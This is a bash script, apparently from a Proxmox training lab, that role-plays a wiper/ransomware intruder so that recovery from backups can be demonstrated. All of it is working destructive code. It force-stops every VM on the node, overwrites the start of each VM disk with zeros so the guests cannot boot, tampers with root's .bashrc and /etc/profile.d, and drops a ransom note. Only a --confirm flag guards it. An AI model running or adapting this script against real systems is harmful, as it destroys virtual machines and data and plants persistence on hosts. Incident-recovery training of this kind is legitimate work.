#!/usr/bin/env bash
#
# 03-attacker-wiper.sh  —  SIMULATED ATTACKER PAYLOAD (lab demo only)
# ===================================================================
# Scenario: an intruder reached the Proxmox web dashboard, opened the node
# Shell (Datacenter > <node> > Shell), and ran this. It role-plays a
# destructive "wiper"/ransomware actor to demonstrate recovery from PBS.
#
# What it does, in order:
#   1. Force-stops EVERY VM on this node (disks must be closed before wiping).
#   2. Zeroes the first WIPE_MB (default 2 MiB) of every VM disk it finds.
#      For QCOW2 that destroys the header + L1/refcount tables; for raw/LVM
#      it destroys the partition table + bootloader. Either way: unbootable.
#   3. Plants a "pwned" banner in the HOST root's ~/.bashrc and in
#      /etc/profile.d/ (so it shows in the dashboard node shell), plus a
#      ransom note in /root.
#
# >>> DESTRUCTIVE. Use ONLY on the throwaway demo lab. Everything it breaks
# >>> is recoverable with 04-restore-from-pbs.sh (assuming you ran a backup).
#
# Safety: refuses to run unless you pass  --confirm
#   ./03-attacker-wiper.sh --confirm
#
set -Eeuo pipefail

WIPE_MB="${WIPE_MB:-2}"
BASHRC="${TARGET_BASHRC:-/root/.bashrc}"
PROFILE_D="/etc/profile.d/zzz-lab-ip-pwned.sh"
RANSOM_NOTE="/root/README_RESTORE_YOUR_FILES.txt"
MARK_BEGIN="# >>> lab-ip-demo attacker banner >>>"
MARK_END="# <<< lab-ip-demo attacker banner <<<"
CONTACT="${ATTACKER_CONTACT:-evil@attacker.example}"
LABEL="${ATTACKER_ID:-LAB-IP-7F3A}"

red(){ printf '\033[1;31m%s\033[0m\n' "$*"; }
log(){ printf '\033[1;31m[attacker]\033[0m %s\n' "$*"; }
die(){ printf '%s\n' "$*" >&2; exit 1; }

[[ ${1:-} == --confirm ]] || die "Refusing to run without --confirm (this DESTROYS all VM disks on this node)."
[[ $EUID -eq 0 && -d /etc/pve ]] || die "Run as root on a Proxmox VE node."
command -v qm >/dev/null || die "qm not found — not a PVE node."

red "################################################################"
red "#  SIMULATED ATTACK IN PROGRESS — wiping all VM disks on $(hostname -s)"
red "################################################################"

# --- the banner text, reused for both locations --------------------------
banner_body() {
cat <<BANNER
echo ''
echo '  ____  __        ___   _ _____ ____  '
echo ' |  _ \\ \\ \\      / / \\ | | ____|  _ \\ '
echo ' | |_) | \\ \\ /\\ / /|  \\| |  _| | | | |'
echo ' |  __/   \\ V  V / | |\\  | |___| |_| |'
echo ' |_|       \\_/\\_/  |_| \\_|_____|____/ '
echo ''
echo '  !! THIS PROXMOX NODE HAS BEEN COMPROMISED !!'
echo '  Every virtual machine disk on this host has been destroyed.'
echo '  Your guests will not boot. Do not bother troubleshooting.'
echo '  To recover, send 1 BTC and your ID ($LABEL) to $CONTACT'
echo '                       -- totally real ransomware (demo) --'
echo ''
BANNER
}

# === 1) stop every VM ====================================================
mapfile -t VMIDS < <(qm list 2>/dev/null | awk 'NR>1 {print $1}')
if ((${#VMIDS[@]} == 0)); then
    log "no VMs found on this node."
else
    log "stopping ${#VMIDS[@]} VM(s): ${VMIDS[*]}"
    for id in "${VMIDS[@]}"; do
        if [[ $(qm status "$id" 2>/dev/null) == *running* ]]; then
            log "  qm stop $id"
            qm stop "$id" --skiplock 1 >/dev/null 2>&1 || qm stop "$id" >/dev/null 2>&1 || true
        fi
    done
    # give QEMU a moment to release the disks
    sleep 3
fi

# === 2) find and wipe every VM disk ======================================
wiped=0
for id in "${VMIDS[@]}"; do
    while IFS= read -r line; do
        # line looks like:  scsi0: store:vmid/vm-...-disk-0.qcow2,size=442M
        case "$line" in *media=cdrom*) continue;; esac          # skip ISOs/CD
        val=${line#*: }                                          # strip "busN: "
        volid=${val%%,*}                                         # storage:volume
        [[ -n $volid && $volid != none ]] || continue
        path=$(pvesm path "$volid" 2>/dev/null) || continue
        if [[ ! -e $path ]]; then
            log "  (skip $volid — $path not present)"
            continue
        fi
        log "  wiping first ${WIPE_MB} MiB of VM $id disk: $path"
        dd if=/dev/zero of="$path" bs=1M count="$WIPE_MB" conv=notrunc status=none 2>/dev/null || \
            log "    !! could not write $path"
        wiped=$((wiped + 1))
    done < <(qm config "$id" 2>/dev/null | grep -E '^(scsi|sata|virtio|ide|efidisk|tpmstate)[0-9]+:')
done
sync
log "destroyed $wiped disk(s)."

# === 3) plant the attacker message =======================================
# (a) host root ~/.bashrc  — covers ssh / su / interactive non-login shells
if [[ -f $BASHRC ]]; then
    sed -i "/$MARK_BEGIN/,/$MARK_END/d" "$BASHRC" 2>/dev/null || true
fi
{ printf '%s\n' "$MARK_BEGIN"; banner_body; printf '%s\n' "$MARK_END"; } >> "$BASHRC"
log "tampered with $BASHRC"

# (b) /etc/profile.d — guarantees it shows in the Proxmox dashboard shell
{ echo '#!/bin/sh'; banner_body; } > "$PROFILE_D"
chmod 0644 "$PROFILE_D"
log "planted $PROFILE_D"

# (c) ransom note
cat > "$RANSOM_NOTE" <<NOTE
YOUR VIRTUAL MACHINES HAVE BEEN DESTROYED.

All VM disks on node $(hostname -s) were overwritten on $(date -u +%FT%TZ).
This is a lab demonstration of a wiper/ransomware incident.

Recovery (the real lesson): restore the affected VM from the Proxmox
Backup Server snapshot, then clean this host. See 04-restore-from-pbs.sh.

  attacker id : $LABEL
  contact     : $CONTACT
NOTE
log "dropped $RANSOM_NOTE"

red "################################################################"
red "#  DONE. VMs are down and their disks are garbage."
red "#  Open a NEW shell on this node to see the attacker banner."
red "################################################################"
